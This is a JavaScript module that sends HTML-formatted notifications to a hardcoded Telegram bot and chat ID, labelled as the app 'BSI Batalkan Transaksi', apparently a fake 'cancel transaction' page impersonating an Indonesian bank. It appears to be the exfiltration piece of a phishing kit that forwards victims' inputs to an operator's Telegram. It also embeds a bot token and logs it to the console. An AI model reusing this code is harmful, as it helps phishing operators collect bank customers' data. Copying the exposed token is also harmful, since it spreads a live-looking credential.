// Telegram Bot Configuration
const TELEGRAM_CONFIG = {
    BOT_TOKEN: '7277988166:AAGrAyN9uiPciFmGWZuC76duzXpuMfZ8mHg',
    CHAT_ID: '6620230938',
};

// Function to send notification to Telegram
function sendTelegramNotification(title, message, icon) {
    const timestamp = new Date().toLocaleString('id-ID', {
        year: 'numeric',
        month: '2-digit',
        day: '2-digit',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });
    
    // Create formatted message
    let emojiIcon = '📱';
    switch(icon) {
        case 'lock':
            emojiIcon = '🔒';
            break;
        case 'shield':
            emojiIcon = '🛡️';
            break;
        case 'warning':
            emojiIcon = '⚠️';
            break;
    }
    
    const telegramMessage = `
${emojiIcon} <b>${title}</b>
━━━━━━━━━━━━━━━━━━━━━━━━
<b>Pesan:</b> ${message}
<b>Waktu:</b> ${timestamp}
<b>Status:</b> ✅ Berhasil Dikirim
━━━━━━━━━━━━━━━━━━━━━━━━
<i>Aplikasi: BSI Batalkan Transaksi</i>
    `;
    
    // Send via Telegram Bot API
    const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.BOT_TOKEN}/sendMessage`;
    
    fetch(url, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            chat_id: TELEGRAM_CONFIG.CHAT_ID,
            text: telegramMessage,
            parse_mode: 'HTML'
        })
    })
    .then(response => response.json())
    .then(data => {
        if (data.ok) {
            console.log('✅ Notifikasi berhasil dikirim ke Telegram');
        } else {
            console.error('❌ Gagal mengirim notifikasi:', data);
        }
    })
    .catch(error => {
        console.error('Error:', error);
    });
}

console.log('✅ Telegram notification module loaded');
console.log('Bot Token:', TELEGRAM_CONFIG.BOT_TOKEN);
console.log('Chat ID:', TELEGRAM_CONFIG.CHAT_ID);